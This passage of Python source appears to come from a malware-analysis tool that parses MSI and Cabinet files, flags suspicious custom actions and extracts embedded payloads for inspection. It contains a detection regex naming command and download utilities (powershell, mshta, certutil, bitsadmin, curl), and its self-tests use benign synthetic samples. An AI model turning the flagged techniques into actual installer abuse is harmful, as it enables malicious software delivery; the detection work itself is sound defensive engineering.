    if t & 0x40:
        flags.append("continue on error")
    if t & 0x80:
        flags.append("asynchronous")
    if t & 0x400:
        flags.append("deferred (in-script)")
        if t & 0x100:
            flags.append("rollback")
        if t & 0x200:
            flags.append("commit")
        if t & 0x800:
            flags.append("no impersonation (runs as SYSTEM)")
    else:
        sched = t & 0x300
        if sched:
            flags.append({0x100: "first sequence", 0x200: "once per process", 0x300: "client repeat"}[sched])
    if t & 0x1000:
        flags.append("terminal-server aware")
    if t & 0x2000:
        flags.append("patch uninstall")
    if t & 0x4000:
        flags.append("hidden target (not logged)")
    return {"base": base, "desc": desc, "category": cat, "flags": flags}


class _MsiDb:
    """Read-only MSI database view on an open olefile.OleFileIO."""

    def __init__(self, ole: Any) -> None:
        self.ole = ole
        self.streams: dict[str, list[str]] = {}
        for e in ole.listdir(streams=True, storages=False):
            self.streams["/".join(msi_decode_name(x) for x in e)] = e
        self.notes: list[str] = []
        self.strings, self.sref = self._string_pool()
        self.columns = self._columns()

    def read(self, name: str, limit: int | None = None) -> bytes:
        e = self.streams.get(name)
        if e is None:
            return b""
        try:
            with self.ole.openstream(e) as fh:
                return fh.read(limit if limit is not None else LIMITS["max_layer_bytes"])
        except Exception:  # noqa: BLE001 - corrupt sector chains
            return b""

    def size(self, name: str) -> int:
        e = self.streams.get(name)
        try:
            return int(self.ole.get_size(e)) if e is not None else 0
        except Exception:  # noqa: BLE001
            return 0

    def _string_pool(self) -> tuple[list[str | None], int]:
        pool, blob = self.read("!_StringPool"), self.read("!_StringData")
        if len(pool) < 4:
            return [None], 2
        head = struct.unpack_from("<I", pool, 0)[0]
        sref = 3 if head & 0x80000000 else 2
        cp = head & 0xFFFF
        enc = "utf-8" if cp == 65001 else (f"cp{cp}" if cp else "cp1252")
        try:
            codecs.lookup(enc)
        except LookupError:
            enc = "cp1252"
        strings: list[str | None] = [None]
        n, i, off = len(pool) // 4, 1, 0
        while i < n and len(strings) < 2_000_000:
            ln, refs = struct.unpack_from("<HH", pool, i * 4)
            if ln == 0 and refs == 0:
                strings.append("")
                i += 1
                continue
            if ln == 0:
                if i + 1 >= n:
                    break
                lo, hi = struct.unpack_from("<HH", pool, (i + 1) * 4)
                ln = (hi << 16) | lo
                i += 2
            else:
                i += 1
            strings.append(blob[off:off + ln].decode(enc, "replace"))
            off += ln
        if off > len(blob):
            self.notes.append("MSI string pool longer than _StringData (truncated database)")
        return strings, sref

    def s(self, ref: int) -> str | None:
        return self.strings[ref] if 0 < ref < len(self.strings) else None

    @staticmethod
    def _width(ctype: int, sref: int) -> int:
        if (ctype & ~0x1000) == 0x0900:      # binary (stream) column
            return 2
        if ctype & 0x0800:
            return sref
        return 2 if (ctype & 0xFF) <= 2 else 4

    def _raw_rows(self, data: bytes, types: list[int]) -> list[list[int]]:
        widths = [self._width(t, self.sref) for t in types]
        rsize = sum(widths)
        if not rsize:
            return []
        nrows = min(len(data) // rsize, _MSI_MAX_ROWS)
        total = len(data) // rsize
        rows = [[0] * len(types) for _ in range(nrows)]
        base = 0
        for j, w in enumerate(widths):
            for r in range(nrows):
                o = base + r * w
                rows[r][j] = int.from_bytes(data[o:o + w], "little")
            base += w * total
        return rows

    def _columns(self) -> dict[str, list[tuple[str, int]]]:
        data = self.read("!_Columns")
        cols: dict[str, list[tuple[int, str, int]]] = {}
        for tab, num, name, typ in self._raw_rows(data, [0x0D48, 0x0502, 0x0D48, 0x0502]):
            tname, cname = self.s(tab), self.s(name)
            if not tname or not cname or not num:
                continue
            cols.setdefault(tname, []).append((num - 0x8000, cname, (typ - 0x8000) & 0xFFFF if typ else 0))
        out: dict[str, list[tuple[str, int]]] = {}
        for t, lst in cols.items():
            out[t] = [(n, ty) for _, n, ty in sorted(lst)]
        for e in self.streams:
            if e.startswith("!") and e[1:] not in out and not e.startswith("!_"):
                self.notes.append(f"table stream {e[1:]} has no _Columns definition")
        return out

    def tables(self) -> list[str]:
        data = self.read("!_Tables")
        names = [self.s(r[0]) for r in self._raw_rows(data, [0x0D48])]
        return [n for n in names if n] or sorted(self.columns)

    def table(self, name: str) -> list[dict]:
        cols = self.columns.get(name)
        if not cols:
            return []
        types = [t for _, t in cols]
        out = []
        for raw in self._raw_rows(self.read("!" + name), types):
            row: dict[str, Any] = {}
            for (cname, ctype), v in zip(cols, raw, strict=True):
                if (ctype & ~0x1000) == 0x0900:
                    row[cname] = "[stream]"
                elif ctype & 0x0800:
                    row[cname] = self.s(v)
                elif (ctype & 0xFF) <= 2:
                    row[cname] = (v - 0x8000) if v else None
                else:
                    row[cname] = (v - 0x80000000) if v else None
            out.append(row)
        return out


def _msi_random_value(v: str) -> bool:
    """Heuristic: long single-token mixed-case alphanumerics with no vowel structure."""
    if not v or len(v) < 10 or not re.fullmatch(r"[A-Za-z0-9]{10,200}", v):
        return False
    if v.isdigit() or v.isupper() and len(v) == 32 or re.fullmatch(r"[0-9A-Fa-f]{16,}", v):
        return False
    changes = sum(1 for a, b in zip(v, v[1:]) if a.isupper() != b.isupper() and a.isalpha() and b.isalpha())
    vowels = sum(1 for c in v.lower() if c in "aeiouy")
    return changes >= len(v) * 0.3 or vowels < len(v) * 0.15


def _msi_parse_ole(ole: Any) -> dict | None:
    """Parse an open OLE file as an MSI database (keeps ``_reader`` for stream access)."""
    clsid = (ole.root.clsid or "").upper() if ole.root is not None else ""
    try:
        db = _MsiDb(ole)
    except Exception as exc:  # noqa: BLE001 - malformed database
        if clsid not in _MSI_CLSIDS:
            return None
        return {"clsid": clsid, "kind": _MSI_CLSIDS[clsid], "error": f"{type(exc).__name__}: {exc}"[:300],
                "tables": [], "custom_actions": [], "sequences": {}, "properties": {}, "files": [],
                "media": [], "binaries": [], "registry": [], "streams": [], "notes": [], "_reader": None}
    if clsid not in _MSI_CLSIDS and "!_StringPool" not in db.streams and "!_Tables" not in db.streams:
        return None
    tables = db.tables()
    props = {r.get("Property") or "": r.get("Value") or "" for r in db.table("Property") if r.get("Property")}
    seqs: dict[str, dict[str, dict]] = {}
    for st in _MSI_SEQ_TABLES:
        for r in db.table(st):
            if r.get("Action"):
                seqs.setdefault(r["Action"], {})[st] = {"sequence": r.get("Sequence"),
                                                       "condition": r.get("Condition") or ""}
    cas = []
    for r in db.table("CustomAction")[:2000]:
        t = r.get("Type") or 0
        info = msi_ca_type(t)
        act = r.get("Action") or ""
        where = seqs.get(act, {})
        seq = where.get("InstallExecuteSequence") or where.get("InstallUISequence") or \
            next(iter(where.values()), {})
        cas.append({"action": act, "type": t, "type_desc": info["desc"] + (
                    " [" + ", ".join(info["flags"]) + "]" if info["flags"] else ""),
                    "category": info["category"], "flags": info["flags"],
                    "source": r.get("Source") or "", "target": r.get("Target") or "",
                    "sequence": seq.get("sequence"), "condition": seq.get("condition", ""),
                    "sequence_tables": sorted(where)})
    files = [{"file": r.get("File"), "component": r.get("Component_"), "name": r.get("FileName"),
              "size": r.get("FileSize"), "version": r.get("Version"), "sequence": r.get("Sequence")}
             for r in db.table("File")[:2000]]
    media = [{"disk_id": r.get("DiskId"), "last_sequence": r.get("LastSequence"),
              "cabinet": r.get("Cabinet") or ""} for r in db.table("Media")]
    binaries = []
    for r in db.table("Binary")[:500]:
        nm = r.get("Name") or ""
        sname = f"Binary.{nm}"
        binaries.append({"name": nm, "stream": sname, "size": db.size(sname)})
    registry = [{"root": r.get("Root"), "key": r.get("Key") or "", "name": r.get("Name") or "",
                 "value": r.get("Value") or ""} for r in db.table("Registry")[:2000]]
    return {"clsid": clsid, "kind": _MSI_CLSIDS.get(clsid, "Windows Installer database"),
            "tables": tables, "custom_actions": cas, "sequences": seqs, "properties": props,
            "files": files, "media": media, "binaries": binaries, "registry": registry,
            "streams": [(s, db.size(s)) for s in sorted(db.streams)[:5000]], "notes": db.notes,
            "_reader": db}


def msi_parse(data: bytes) -> dict | None:
    """Parse an MSI database: {"clsid","kind","tables","custom_actions","sequences","properties",
    "files","media","binaries","registry","streams","notes"} or None when it is not an MSI."""
    olefile_mod = optional_import("olefile")
    if olefile_mod is None:
        return None
    try:
        ole = olefile_mod.OleFileIO(data)
    except Exception:  # noqa: BLE001
        return None
    try:
        info = _msi_parse_ole(ole)
        if info is not None:
            info.pop("_reader", None)
        return info
    finally:
        with contextlib.suppress(Exception):
            ole.close()


_MSI_CA_SEVERITY = {"exec_binary": 40, "script_binary": 40, "script_inline": 40, "script_property": 35,
                    "exec_cmd": 35, "exec_file": 15, "script_file": 25}


@provide("documents_msi_extract")
def documents_msi_extract(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
    """MSI/MSP/MST: tables -> ctx.document['msi'], findings and Children (Binary streams,
    script custom actions, command lines, embedded cabinets).  None when not an MSI."""
    olefile_mod = optional_import("olefile")
    if olefile_mod is None:
        return None
    try:
        ole = olefile_mod.OleFileIO(layer.data)
    except Exception:  # noqa: BLE001
        return None
    try:
        info = _msi_parse_ole(ole)
        if info is None:
            return None
        return _msi_extract(ctx, layer, info)
    finally:
        with contextlib.suppress(Exception):
            ole.close()


def _msi_extract(ctx: AnalysisContext, layer: Layer, info: dict) -> list[Child]:
    db: _MsiDb | None = info.pop("_reader", None)
    src = layer.label()
    md = ctx.document.setdefault("metadata", {})
    md["format"] = info["kind"]
    if info.get("error"):
        layer.notes.append(f"MSI database not parsed: {info['error']}")
    layer.notes.append(f"{info['kind']}: {len(info['tables'])} tables, {len(info['custom_actions'])} custom "
                       f"action(s), {len(info['files'])} file(s), {len(info['binaries'])} Binary stream(s)")
    layer.notes.extend(info.get("notes", [])[:10])
    for name, size in info.get("streams", []):
        note = "table" if name.startswith("!") else ("Binary table stream" if name.startswith("Binary.") else "")
        _ctr_struct(ctx, name, "msi_table" if name.startswith("!") else "stream", size, note)
    bins_used = {c["source"]: c for c in info["custom_actions"] if c["category"] in ("exec_binary", "script_binary")}
    ctx.document["msi"] = {
        "custom_actions": [{k: c[k] for k in ("action", "type", "type_desc", "source", "target", "sequence",
                                                "condition", "category")} for c in info["custom_actions"]],
        "properties": dict(list(info["properties"].items())[:500]),
        "files": info["files"][:500], "binaries": info["binaries"], "media": info["media"],
        "tables": info["tables"], "registry": info["registry"][:200]}
    children: list[Child] = []
    budget = _CtrBudget(ctx, layer)
    nest = _ctr_nesting(ctx, layer) + 1
    # Binary streams (custom action DLL/EXE/scripts, UI bitmaps, WiX helper DLLs).
    for b in info["binaries"]:
        if db is None or not budget.admit(b["stream"], b["size"]):
            continue
        blob = db.read(b["stream"])
        if not blob:
            continue
        ca = bins_used.get(b["name"])
        lang = None
        kind = None
        if ca and ca["type"] & 0x3F in (5, 6):
            lang, kind = ("jscript" if ca["type"] & 0x3F == 5 else "vbscript"), "script"
        pe = blob[:2] == b"MZ" and b"PE\x00\x00" in blob[:4096]
        b["sha256"] = sha256_hex(blob)
        b["pe"] = pe
        b["used_by"] = ca["action"] if ca else None
        ctx.document.setdefault("embedded", []).append({
            "name": b["stream"], "type": "pe" if pe else (_doc_magic_type(blob, b["name"]) if "_doc_magic_type" in globals() else ""),
            "size": len(blob), "sha256": b["sha256"], "source": f"MSI Binary table ({src})", "layer_id": None})
        children.append(Child(data=blob, technique="MSI Binary table stream extraction", engine="msi",
                              kind=kind, lang=lang, name=b["stream"], is_payload=pe,
                              source=f"MSI Binary stream {b['name']}" + (f" (custom action {ca['action']})" if ca else ""),
                              meta={"container_nesting": nest, "msi_custom_action": ca["action"] if ca else None}))
    # Embedded cabinets ('#name' in the Media table).
    for m in info["media"]:
        cab = m.get("cabinet") or ""
        if not cab.startswith("#") or db is None:
            continue
        sname = cab[1:]
        if not budget.admit(sname, db.size(sname)):
            continue
        blob = db.read(sname)
        if blob:
            ctx.document.setdefault("embedded", []).append({
                "name": sname, "type": "cab" if blob[:4] == b"MSCF" else "", "size": len(blob),
                "sha256": sha256_hex(blob), "source": f"MSI Media table ({src})", "layer_id": None})
            children.append(Child(data=blob, technique="MSI embedded cabinet extraction", engine="msi",
                                  name=sname, source=f"MSI embedded cabinet {sname}",
                                  meta={"container_nesting": nest}))
    # Script / command-line custom actions.
    for c in info["custom_actions"]:
        base = c["type"] & 0x3F
        text = ""
        if base in (37, 38):
            text = c["target"]
        elif base in (53, 54):
            text = info["properties"].get(c["source"], "")
        if text and budget.admit(c["action"], len(text)):
            children.append(Child(data=text.encode("utf-8", "replace"), technique="MSI custom action script",
                                  engine="msi", kind="script", lang="jscript" if base in (37, 53) else "vbscript",
                                  name=f"CustomAction {c['action']}", source=f"MSI custom action {c['action']}",
                                  meta={"container_nesting": nest}))
        if base in (34, 50) and c["target"]:
            exe = c["source"] if base == 34 else info["properties"].get(c["source"], c["source"])
            cmd = c["target"] if base == 34 else f"{exe} {c['target']}".strip()
            c["command"] = cmd
            if budget.admit(c["action"], len(cmd)):
                children.append(Child(data=cmd.encode("utf-8", "replace"), technique="MSI custom action command line",
                                      engine="msi", kind="script",
                                      lang="powershell" if re.search(r"(?i)\b(powershell|pwsh)\b", cmd) else "batch",
                                      name=f"CustomAction {c['action']}", source=f"MSI custom action {c['action']}",
                                      meta={"container_nesting": nest}))
    for c in info["custom_actions"]:
        for txt in (c["target"], c.get("command", "")):
            for u in re.findall(r"(?i)\b(?:https?|ftp)://[^\s\"'<>]{3,500}", txt or ""):
                ctx.add_ioc("url", u, f"MSI custom action {c['action']}")
    for k, v in info["properties"].items():
        for u in re.findall(r"(?i)\b(?:https?|ftp)://[^\s\"'<>]{3,500}", v or ""):
            ctx.add_ioc("url", u, f"MSI property {k}")
    for r in info["registry"]:
        key = r["key"] or ""
        if _MSI_RUN_KEY_RE.search(key):
            root = {0: "HKCR", 1: "HKCU", 2: "HKLM", 3: "HKU", -1: "HKCU/HKLM"}.get(r["root"], "")
            ctx.add_ioc("registry", f"{root}\\{key}\\{r['name']}".strip("\\"), f"MSI Registry table ({src})")
            ctx.add_finding("msi_registry_autorun", "MSI writes an autorun / persistence registry value", "high",
                            30, f"{root}\\{key} {r['name']} = {r['value'][:200]}", ["T1547.001"], src, "persistence")
    _msi_findings(ctx, info, src)
    return children[: LIMITS["max_children_per_layer"]]


def _msi_findings(ctx: AnalysisContext, info: dict, src: str) -> None:
    cas = info["custom_actions"]
    scheduled = [c for c in cas if c["sequence_tables"]]
    bins = {b["name"]: b for b in info["binaries"]}
    for c in cas:
        cat, base = c["category"], c["type"] & 0x3F
        if not c["sequence_tables"] and cat not in ("exec_binary", "script_binary", "exec_cmd", "script_inline"):
            continue
        where = (f"{', '.join(c['sequence_tables'])} seq {c['sequence']}" if c["sequence_tables"]
                 else "not scheduled (may be called from UI events)")
        flags = (" (" + ", ".join(c["flags"]) + ")") if c["flags"] else ""
        if cat == "exec_binary":
            b = bins.get(c["source"], {})
            what = "DLL" if base == 1 else "EXE"
            ctx.add_finding("msi_ca_embedded_binary", f"MSI custom action runs an embedded {what}", "high", 40,
                            f"{c['action']}: type {c['type']} {c['type_desc']}; Binary '{c['source']}' "
                            f"({b.get('size', '?')} bytes{', PE' if b.get('pe') else ''})"
                            + (f", entry point '{c['target'][:100]}'" if c["target"] else "") + f"; {where}{flags}",
                            ["T1218.007", "T1204.002"], src, "execution")
        elif cat in ("script_binary", "script_inline", "script_property", "script_file"):
            ctx.add_finding("msi_ca_script", "MSI custom action runs a script", "high",
                            _MSI_CA_SEVERITY.get(cat, 30),
                            f"{c['action']}: type {c['type']} {c['type_desc']}; source '{c['source'][:80]}'; {where}",
                            ["T1218.007", "T1059.005" if base in (6, 22, 38, 54) else "T1059.007"], src, "execution")
        elif cat == "exec_cmd":
            cmd = c.get("command") or c["target"]
            lol = re.search(r"(?i)\b(powershell|pwsh|cmd(?:\.exe)?\s*/[ck]|mshta|rundll32|regsvr32|certutil|"
                            r"bitsadmin|wscript|cscript|curl|msiexec)\b", cmd or "")
            ctx.add_finding("msi_ca_command", "MSI custom action runs a command line", "high",
                            45 if lol else 35, f"{c['action']} ({where}): {cmd[:300]}",
                            ["T1218.007", "T1059.003"], src, "execution")
        elif cat == "exec_file" and c["flags"] and "no impersonation (runs as SYSTEM)" in c["flags"]:
            ctx.add_finding("msi_ca_system_exe", "MSI custom action runs an installed program as SYSTEM", "low", 8,
                            f"{c['action']}: {c['type_desc']}", ["T1218.007"], src, "execution")
    executing = [c for c in scheduled if c["category"] in ("exec_binary", "script_binary", "script_inline",
                                                            "script_property", "exec_cmd")]
    if executing and not info["files"]:
        ctx.add_finding("msi_ca_only", "MSI installs no files and only runs custom action code", "high", 30,
                        f"{len(executing)} executing custom action(s), File table empty: the package is a "
                        "launcher, not an installer", ["T1218.007", "T1204.002"], src, "delivery")
    props = info["properties"]
    rnd = [k for k, v in props.items() if k.upper().startswith(("ARP", "PRODUCT", "MANUFACTURER")) and _msi_random_value(v)]
    if rnd:
        ctx.add_finding("msi_random_properties", "MSI properties with random / obfuscated values", "low", 8,
                        ", ".join(rnd[:10]), ["T1027"], src, "obfuscation")
    stealth = [k for k in ("ARPNOREMOVE", "ARPSYSTEMCOMPONENT", "DISABLEROLLBACK", "MSIFASTINSTALL") if k in props]
    if executing and len(stealth) >= 2:
        ctx.add_finding("msi_stealth_properties", "MSI hides itself / disables rollback", "low", 5,
                        ", ".join(stealth), ["T1564"], src, "evasion")


# --- Cabinet (MS-CAB) -------------------------------------------------------------------
# Stored and MSZIP folders are unpacked with zlib (each CFDATA block is "CK" + raw
# deflate with the previous 32 KiB as dictionary); LZX/Quantum folders are listed only.

def cab_parse(data: bytes, extract: bool = True) -> dict | None:
    """{"files": [{"name","size","folder","data"?}], "folders": [{"compression"}], "notes": []} or None."""
    if len(data) < 36 or data[:4] != b"MSCF":
        return None
    try:
        cb_cab, = struct.unpack_from("<I", data, 8)
        coff_files, = struct.unpack_from("<I", data, 16)
        n_folders, n_files, flags = struct.unpack_from("<HHH", data, 26)
        pos = 36
        res_folder = res_data = 0
        if flags & 4:
            cb_hdr, res_folder, res_data = struct.unpack_from("<HBB", data, pos)
            pos += 4 + cb_hdr
        for bit in (1, 2):
            if flags & bit:
                for _ in range(2):
                    pos = data.index(b"\x00", pos) + 1
        folders = []
        for _ in range(min(n_folders, 1000)):
            start, n_data, comp = struct.unpack_from("<IHH", data, pos)
            pos += 8 + res_folder
            folders.append({"start": start, "blocks": n_data, "type": comp & 0x0F,
                            "compression": {0: "stored", 1: "MSZIP", 2: "Quantum", 3: "LZX"}.get(comp & 0x0F, "?")})
        files = []
        pos = coff_files
        for _ in range(min(n_files, 5000)):
            size, off, ifold, _d, _t, attr = struct.unpack_from("<IIHHHH", data, pos)
            end = data.index(b"\x00", pos + 16)
            raw = data[pos + 16:end]
            pos = end + 1
            files.append({"name": raw.decode("utf-8" if attr & 0x80 else "cp1252", "replace"),
                          "size": size, "offset": off, "folder": ifold})
    except (struct.error, ValueError):
        return None
    notes: list[str] = []
    out = {"files": files, "folders": [{"compression": f["compression"]} for f in folders], "notes": notes,
           "size": cb_cab}
    if not extract:
        return out
    budget = LIMITS["max_layer_bytes"]
    for fi, f in enumerate(folders):
        if f["type"] not in (0, 1):
            notes.append(f"folder {fi}: {f['compression']} compression not supported (files listed only)")
            continue
        buf = bytearray()
        p = f["start"]
        try:
            for _ in range(f["blocks"]):
                _cs, cb, _ucb = struct.unpack_from("<IHH", data, p)
                p += 8 + res_data
                blk = data[p:p + cb]
                p += cb
                if f["type"] == 0:
                    buf += blk
                else:
                    if blk[:2] != b"CK":
                        raise ValueError("bad MSZIP block")
                    d = zlib.decompressobj(-15, zdict=bytes(buf[-32768:])) if buf else zlib.decompressobj(-15)
                    buf += d.decompress(blk[2:], budget - len(buf) + 1)
                if len(buf) > budget:
                    notes.append(f"folder {fi}: larger than the per-layer limit; truncated")
                    break
        except (struct.error, ValueError, zlib.error) as exc:
            notes.append(f"folder {fi}: decompression failed ({exc})")
        for fl in files:
            if fl["folder"] == fi and fl["offset"] + fl["size"] <= len(buf):
                fl["data"] = bytes(buf[fl["offset"]:fl["offset"] + fl["size"]])
    return out


@extractor("cab", kinds=("binary", "unknown"), priority=34)
def _ctr_extract_cab(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
    """Microsoft Cabinet (MSCF): members as children (stored / MSZIP)."""
    if layer.data[:4] != b"MSCF" or not _ctr_guard(ctx, layer):
        return None
    info = cab_parse(layer.data)
    if info is None:
        return None
    layer.notes.append(f"Microsoft Cabinet: {len(info['files'])} file(s), folders "
                       + ", ".join(f["compression"] for f in info["folders"]))
    layer.notes.extend(info["notes"][:10])
    budget = _CtrBudget(ctx, layer)
    kids = []
    for f in info["files"]:
        _ctr_struct(ctx, f"{layer.name or 'cab'}/{f['name']}", "cab_member", f["size"],
                    "" if "data" in f else "not extracted")
        if "data" in f and budget.admit(f["name"], len(f["data"])):
            kids.append(_ctr_child(ctx, layer, f["data"], f["name"], "Cabinet member extraction", "cab"))
    return kids


# --- MSI / CAB selftests (synthetic, benign) ---------------------------------------------

def _msi_test_encode(name: str, table: bool = False) -> str:
    """Inverse of msi_decode_name (Wine encode_streamname)."""
    out = ["\u4840"] if table else []
    i = 0
    while i < len(name):
        a = _MSI_B64.find(name[i])
        if a < 0:
            out.append(name[i])
            i += 1
            continue
        b = _MSI_B64.find(name[i + 1]) if i + 1 < len(name) else -1
        if b >= 0:
            out.append(chr(0x3800 + a + (b << 6)))
            i += 2
        else:
            out.append(chr(0x4800 + a))
            i += 1
    return "".join(out)


def _msi_test_build(tables: dict[str, tuple[list[tuple[str, int]], list[list]]], streams: dict[str, bytes]) -> bytes:
    """Minimal MSI: tables {name: ([(col, type)], rows)} + extra streams, written with the CFB test writer."""
    strings: list[str] = []
    index: dict[str, int] = {}

    def sid(v: str | None) -> int:
        if v is None:
            return 0
        if v not in index:
            strings.append(v)
            index[v] = len(strings)
        return index[v]
    col_rows = []
    for t, (cols, _rows) in tables.items():
        for n, (c, ty) in enumerate(cols, 1):
            col_rows.append([t, n, c, ty])
    all_tabs = dict(tables)
    all_tabs["_Columns"] = ([("Table", 0x2D48), ("Number", 0x2502), ("Name", 0x2D48), ("Type", 0x0502)], col_rows)
    all_tabs["_Tables"] = ([("Name", 0x2D48)], [[t] for t in tables])
    out: dict[str, bytes] = {}
    for t, (cols, rows) in all_tabs.items():
        blob = bytearray()
        for j, (_c, ty) in enumerate(cols):
            for r in rows:
                v = r[j]
                if (ty & ~0x1000) == 0x0900:
                    blob += b"\x00\x00"
                elif ty & 0x0800:
                    blob += struct.pack("<H", sid(v))
                elif (ty & 0xFF) <= 2:
                    blob += struct.pack("<H", 0 if v is None else v + 0x8000)
                else:
                    blob += struct.pack("<I", 0 if v is None else (v + 0x80000000) & 0xFFFFFFFF)
        out[_msi_test_encode(t, True)] = bytes(blob)
    pool = bytearray(struct.pack("<HH", 1252, 0))
    for s0 in strings:
        pool += struct.pack("<HH", len(s0.encode("cp1252")), 1)
    out[_msi_test_encode("_StringPool", True)] = bytes(pool)
    out[_msi_test_encode("_StringData", True)] = "".join(strings).encode("cp1252")
    for k, v in streams.items():
        out[_msi_test_encode(k)] = v
    return _doc_test_cfb(out, root_clsid=uuid.UUID("000C1084-0000-0000-C000-000000000046").bytes_le)


def _msi_test_sample() -> bytes:
    stub = b"MZ" + b"\x00" * 58 + struct.pack("<I", 64) + b"PE\x00\x00" + b"\x00" * 200 + b"hello"
    s, i16 = 0x1DFF, 0x1502
    return _msi_test_build({
        "Property": ([("Property", 0x2D48), ("Value", s)],
                     [["ProductName", "Hello"], ["ARPCOMMENTS", "qXzTkWbVnRpLmQ"], ["ARPNOREMOVE", "1"],
                      ["DISABLEROLLBACK", "1"]]),
        "Binary": ([("Name", 0x2D48), ("Data", 0x1900)], [["Stub", None]]),
        "CustomAction": ([("Action", 0x2D48), ("Type", 0x0502), ("Source", s), ("Target", s)],
                         [["RunStub", 65, "Stub", "Entry"], ["Cmd", 34, "SystemFolder", "cmd.exe /c echo hello"],
                          ["Vbs", 38, None, 'MsgBox "hello"']]),
        "InstallExecuteSequence": ([("Action", 0x2D48), ("Condition", s), ("Sequence", i16)],
                                   [["RunStub", None, 1400], ["Cmd", "NOT Installed", 1401], ["Vbs", None, 1402]]),
    }, {"Binary.Stub": stub})


@selftest("containers: MSI tables, custom actions and Binary payload", "documents")
def _st_ctr_msi() -> None:
    data = _msi_test_sample()
    info = msi_parse(data)
    assert info and info["clsid"] == "000C1084-0000-0000-C000-000000000046", info
    assert info["properties"]["ProductName"] == "Hello"
    ca = {c["action"]: c for c in info["custom_actions"]}
    assert ca["RunStub"]["category"] == "exec_binary" and "continue on error" in ca["RunStub"]["flags"]
    assert ca["RunStub"]["sequence"] == 1400 and ca["Cmd"]["condition"] == "NOT Installed", ca
    assert msi_ca_type(3072 | 1 | 0x800)["flags"] == ["deferred (in-script)", "no impersonation (runs as SYSTEM)"]
    ctx = AnalysisContext(data, "t.msi")
    try:
        root = ctx.add_layer(data, name="t.msi")
        root.kind = "ole"
        kids = documents_msi_extract(ctx, root) or []
        assert any(k.is_payload and k.name == "Binary.Stub" for k in kids), [k.name for k in kids]
        assert any(k.lang == "vbscript" and b"MsgBox" in k.data for k in kids)
        assert any(k.lang == "batch" and b"echo hello" in k.data for k in kids)
        for key in ("msi_ca_embedded_binary", "msi_ca_only", "msi_ca_command", "msi_ca_script",
                    "msi_random_properties"):
            assert key in ctx.findings, (key, list(ctx.findings))
        assert ctx.document["msi"]["custom_actions"][0]["type_desc"].startswith("DLL stored in the Binary table")
        assert any(s["path"] == "!CustomAction" for s in ctx.document["structure"])
    finally:
        ctx.cleanup()
    det = next((d for d in REG.detectors if d.name == "documents:office"), None)
    if det is not None:
        r = det.fn(data, "t.msi")
        assert r and r["kind"] == "ole" and "Windows Installer" in r["detail"], r


@selftest("containers: Cabinet (MSZIP) members extracted", "documents")
def _st_ctr_cab() -> None:
    payload = b"echo hello\r\n" * 20
    co = zlib.compressobj(9, zlib.DEFLATED, -15)
    blk = b"CK" + co.compress(payload) + co.flush()
    name = b"hello.bat\x00"
    hdr_len, folder_len, file_len = 36, 8, 16 + len(name)
    data_off = hdr_len + folder_len + file_len
    total = data_off + 8 + len(blk)
    cab = (b"MSCF" + struct.pack("<IIIII", 0, total, 0, hdr_len + folder_len, 0) + bytes([3, 1]) +
           struct.pack("<HHHHH", 1, 1, 0, 0, 0) + struct.pack("<IHH", data_off, 1, 1) +
           struct.pack("<IIHHHH", len(payload), 0, 0, 0, 0, 0x20) + name +
           struct.pack("<IHH", 0, len(blk), len(payload)) + blk)
    info = cab_parse(cab)
    assert info and info["files"][0]["name"] == "hello.bat" and info["files"][0].get("data") == payload, info
    ctx = AnalysisContext(cab, "t.cab")
    try:
        root = ctx.add_layer(cab, name="t.cab")
        root.kind = "binary"
        kids = _ctr_extract_cab(ctx, root) or []
        assert len(kids) == 1 and kids[0].data == payload
    finally:
        ctx.cleanup()
